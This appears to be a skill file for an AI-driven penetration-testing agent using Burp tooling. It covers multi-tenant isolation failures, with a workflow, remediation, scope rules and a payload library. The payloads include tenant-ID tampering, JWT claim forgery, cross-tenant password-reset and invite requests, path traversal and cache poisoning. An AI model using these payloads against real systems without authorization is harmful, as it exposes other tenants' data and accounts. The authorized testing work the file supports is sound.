---
skill: multi-tenant-isolation-failure
name: Multi-Tenant Isolation Failure Testing
version: 1.0.0
category: authorization
severity: critical
owasp: [A01:2021]
cwe: [CWE-639, CWE-285]
tags: [vapt, authz, multi-tenant, tenant, isolation]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, tenant_a_account, tenant_b_account, tenant_ids]
outputs: [findings.json, poc/, evidence/]
---

# Multi-Tenant Isolation Failure

## Purpose
Detect failures in tenant isolation — cross-tenant data access,
cross-tenant actions, tenant-parameter tampering, and shared-resource
leaks in multi-tenant SaaS.

## When to Use
- SaaS apps with tenants/orgs/companies/workspaces/teams.
- Multi-tenant APIs.
- Apps with subdomain-per-tenant (`tenant.app.com`).
- Apps with tenant ID in URL/body/header/JWT.
- Shared databases (multi-tenant row-level isolation).
- Shared filesystem (per-tenant directories).
- Shared cache (per-tenant keys).

## Preconditions & Signals
- Tenant ID in URL/body/header/JWT.
- `X-Tenant-Id` header.
- `tenant_id`, `org_id`, `company_id`, `workspace_id`, `team_id`
  parameters.
- Subdomain-based tenants (`acme.app.com`, `globex.app.com`).
- Tenant claim in JWT (`tid`, `tenant`, `org`).
- Shared database with `tenant_id` column.
- Shared file storage with tenant directories.
- Shared cache keys.

## Agent Workflow
1. **Identify tenant model**:
   - Tenant ID location: URL, body, header, JWT, subdomain.
   - Tenant isolation model: DB row-level, separate DB, separate
     schema, separate infra.
2. **Obtain test accounts** — tenant A and tenant B (both same role
   within their tenant).
3. **Baseline** — tenant A accesses their own data; tenant B accesses
   their own data.
4. **Test tenant parameter tampering**:
   - Change `tenant_id` in URL/body/header to tenant B.
   - Change `X-Tenant-Id` header to tenant B.
   - Change JWT `tid`/`tenant` claim to tenant B.
   - Change subdomain to tenant B's subdomain.
5. **Test cross-tenant object access**:
   - Object IDs from tenant B accessed by tenant A.
   - Object IDs from tenant B guessed or enumerated.
   - Object IDs from tenant B visible in list responses.
6. **Test cross-tenant listing**:
   - Does tenant A's listing endpoint return tenant B's objects?
   - Does pagination leak across tenants?
   - Does search return cross-tenant results?
7. **Test cross-tenant export / import**:
   - Does tenant A export data from tenant B?
   - Does import accept data from tenant B?
8. **Test cross-tenant admin**:
   - Does tenant A admin access tenant B admin features?
   - Does tenant A admin see tenant B's users?
9. **Test cross-tenant auth**:
   - Does tenant A admin invite tenant B user?
   - Does tenant A user accept invite from tenant B?
   - Does tenant A admin reset tenant B user's password?
10. **Test cross-tenant session**:
    - Does tenant A's session work on tenant B's subdomain?
    - Does tenant A's JWT work on tenant B's API?
11. **Test cross-tenant cache**:
    - Does tenant A's cached response get served to tenant B?
    - Cache poisoning via `Host` header.
12. **Test cross-tenant filesystem**:
    - Path traversal across tenant directories.
    - Symlinks.
    - Shared upload directories.
13. **Test cross-tenant WebSocket**:
    - Does tenant A's WS subscribe to tenant B's channel?
14. **Test cross-tenant GraphQL**:
    - Does tenant A's GraphQL query return tenant B's data?
15. **Test cross-tenant background jobs**:
    - Does tenant A's job affect tenant B?
    - Does tenant A trigger tenant B's job?
16. **Test subdomain takeover**:
    - Is tenant B's subdomain unclaimed? (Cross-ref subdomain
      takeover.)
17. **Confirm** — tenant A accesses tenant B's data or performs
    action on tenant B.
18. **Evidence** — both tenants, request/response, data accessed.

## Payload Library

**Tenant parameter tampering — query**
```
?tenant_id=2
?tenantId=2
?tenant=2
?org_id=2
?orgId=2
?org=2
?company_id=2
?companyId=2
?workspace_id=2
?workspaceId=2
?team_id=2
?teamId=2
?account_id=2
?accountId=2
```

**Tenant parameter tampering — body**
```json
{"tenant_id": 2}
{"tenantId": 2}
{"tenant": 2}
{"org_id": 2}
{"orgId": 2}
{"company_id": 2}
{"workspace_id": 2}
{"team_id": 2}
{"account_id": 2}
```

**Tenant parameter tampering — header**
```http
X-Tenant-Id: 2
X-Tenant: 2
X-Org-Id: 2
X-Org: 2
X-Company-Id: 2
X-Workspace-Id: 2
X-Account-Id: 2
X-Team-Id: 2
```

**Tenant parameter tampering — JWT claim**
```
Header: {"alg":"HS256","typ":"JWT"}
Payload: {"sub":"<tenant-a-user>","tid":"2","tenant":"2","role":"admin"}
```

**Tenant parameter tampering — cookie**
```http
Cookie: session=<tenant-a>; tenant_id=2
Cookie: tenant=2
Cookie: org=2
```

**Subdomain tenant switching**
```
https://tenant-a.target.example/api/users
https://tenant-b.target.example/api/users
```
(Copy session cookie from tenant-a to tenant-b — does it work?)

**Subdomain cookie domain manipulation**
```
Cookie: session=<tenant-a>; domain=.target.example
```
(If cookie is set for parent domain, it's sent to tenant-b.)

**Cross-tenant object access — direct**
```http
GET /api/users/<tenant-b-user-id> HTTP/1.1
Cookie: session=<tenant-a>
```

**Cross-tenant object access — list**
```http
GET /api/users HTTP/1.1
Cookie: session=<tenant-a>
```
(Does it return tenant-b users?)

**Cross-tenant object access — search**
```http
GET /api/search?q=x HTTP/1.1
Cookie: session=<tenant-a>
```
(Does it return tenant-b results?)

**Cross-tenant object access — export**
```http
POST /api/export HTTP/1.1
Cookie: session=<tenant-a>
Content-Type: application/json

{"format":"csv","all":true}
```
(Does it export tenant-b data?)

**Cross-tenant object access — bulk**
```json
{"ids": ["tenant-a-id", "tenant-b-id"]}
```

**Cross-tenant invite**
```http
POST /api/invite HTTP/1.1
Cookie: session=<tenant-a-admin>
Content-Type: application/json

{"email":"user@tenant-b.example","role":"admin"}
```
(Does it invite a tenant-b user to tenant-a?)

**Cross-tenant accept invite**
```http
POST /api/invite/accept HTTP/1.1
Cookie: session=<tenant-a-user>
Content-Type: application/json

{"token":"<tenant-b-invite-token>"}
```

**Cross-tenant password reset**
```http
POST /api/password/reset HTTP/1.1
Cookie: session=<tenant-a-admin>
Content-Type: application/json

{"email":"user@tenant-b.example"}
```
(Does it reset tenant-b user's password?)

**Cross-tenant admin feature**
```http
GET /api/admin/users HTTP/1.1
Cookie: session=<tenant-a-admin>
```
(Does it return tenant-b users?)

**Cross-tenant GraphQL**
```graphql
query {
  users(tenant: "2") { id email }
}
query {
  users(filter: {tenant_id: 2}) { id email }
}
```

**Cross-tenant WebSocket**
```json
{"type":"subscribe","channel":"tenant:2"}
{"type":"message","to":"tenant:2","body":"pwned"}
```

**Cross-tenant cache poisoning**
```http
GET /api/home HTTP/1.1
Host: tenant-a.target.example
Cookie: session=<tenant-a>

GET /api/home HTTP/1.1
Host: tenant-b.target.example
Cookie: session=<tenant-b>
```
(Does tenant-b receive tenant-a's cached response?)

**Cross-tenant filesystem path traversal**
```
GET /files/tenant-b/secret.txt
GET /files/../tenant-b/secret.txt
GET /files/tenant-a/../tenant-b/secret.txt
GET /files?path=/tenant-b/secret.txt
```

**Cross-tenant subdomain takeover**
```
Check tenant-b.target.example is unclaimed
If yes, register it → serve attacker content
```

**Tenant enumeration**
```
?tenant_id=1
?tenant_id=2
?tenant_id=3
...
```
(Check if response differs → tenant exists or not.)

**Tenant ID guessing**
```
- Numeric: 1, 2, 3, ...
- UUID: leaked in responses
- Slug: "acme", "globex", ...
```

**Combined: cross-tenant + role**
```http
GET /api/admin/users HTTP/1.1
Cookie: session=<tenant-a-admin>
X-Tenant-Id: 2
```
(Does it return tenant-b users as tenant-b admin?)

**JWT `tid` claim tampering**
```
1. Decode JWT
2. Change `tid` from "1" to "2"
3. Re-encode (requires knowing secret or alg:none)
4. Send to API
```
(Cross-ref `20-weak-authentication-mechanism` for JWT attacks.)

**Tenant isolation via header spoofing**
```http
X-Forwarded-Host: tenant-b.target.example
X-Original-URL: /api/tenant-b/users
```

**Tenant isolation via Host header**
```http
Host: tenant-b.target.example
```
(Same cookie, different Host — does it serve tenant-b content?)

**Tenant isolation via Origin**
```http
Origin: https://tenant-b.target.example
```
(Does CORS allow tenant-a session to read tenant-b?)

**Tenant isolation via Referer**
```http
Referer: https://tenant-b.target.example/
```

**Tenant isolation via API version**
```
/api/v1/users  (tenant-a)
/api/v2/users  (multi-tenant — does it check?)
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Tenant A sees tenant B's data | Cross-tenant leak confirmed |
| Tenant A performs action on tenant B | Cross-tenant action confirmed |
| Tenant A admin sees tenant B's users | Cross-tenant admin confirmed |
| Tenant parameter tampering works | Confirmed |
| X-Tenant-Id header works | Confirmed |
| JWT `tid` tampering works | Confirmed |
| Cross-tenant cache | Confirmed |
| Cross-tenant WebSocket | Confirmed |
| Cross-tenant password reset | Confirmed, critical |
| Cross-tenant invite | Confirmed |

## False Positives
- Response returns 200 but data is empty.
- Response returns 200 but only tenant A's own data (tenant filter
  works).
- Response returns 200 but data is public/global.
- WAF blocks request.
- Tenant parameter accepted but ignored server-side.
- Tenant ID in URL but session binds tenant server-side.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate endpoints and
  tenant parameters.
- `send_http1_request` with tenant A session + tenant B parameters.
- `set_active_editor_contents` for Repeater; use with Intruder for
  tenant ID enumeration.
- Maintain separate cookie jars for tenant A and tenant B.
- Compare responses across tenants.
- For subdomain testing, use `Host` header manipulation (if MCP
  supports).

## Reporting
Endpoint, tenant A session, tenant B parameter, response (tenant B
data), impact (cross-tenant data disclosure, cross-tenant action,
tenant admin takeover), CVSS (critical).

## Remediation
- Enforce tenant isolation at the data layer.
- Row-level security (RLS) in database.
- Always filter by `tenant_id` from session, not request.
- Never trust client-supplied tenant_id.
- Validate tenant_id against session tenant.
- Use tenant-scoped DB queries (ORM filters).
- Enforce tenant boundary in authz middleware.
- Tenant-scoped sessions (session binds to tenant).
- Tenant-scoped JWT (`tid` claim verified against session).
- Tenant-scoped cache keys.
- Tenant-scoped filesystem paths.
- Tenant-scoped WebSocket channels.
- Tenant-scoped background jobs.
- Tenant-scoped API keys.
- Do not leak tenant IDs in responses.
- Subdomain isolation (each tenant has own subdomain, own cookie
  domain).
- Log and alert on cross-tenant access attempts.
- Test tenant isolation in CI (contract tests).

## Safety & Rules
- Authorized scope only.
- Use provided test accounts (tenant A, tenant B).
- Do not access real tenant data.
- Do not modify real tenant data.
- Stop at proof.
- Do not use cross-tenant access to compromise real tenants.
- Clean up test artifacts.
- Log every request.

## References
- OWASP ASVS V4.1
- CWE-639 / CWE-285
- OWASP Top 10 A01:2021
- "Multi-tenant security" research
- AWS / Azure multi-tenant architecture guides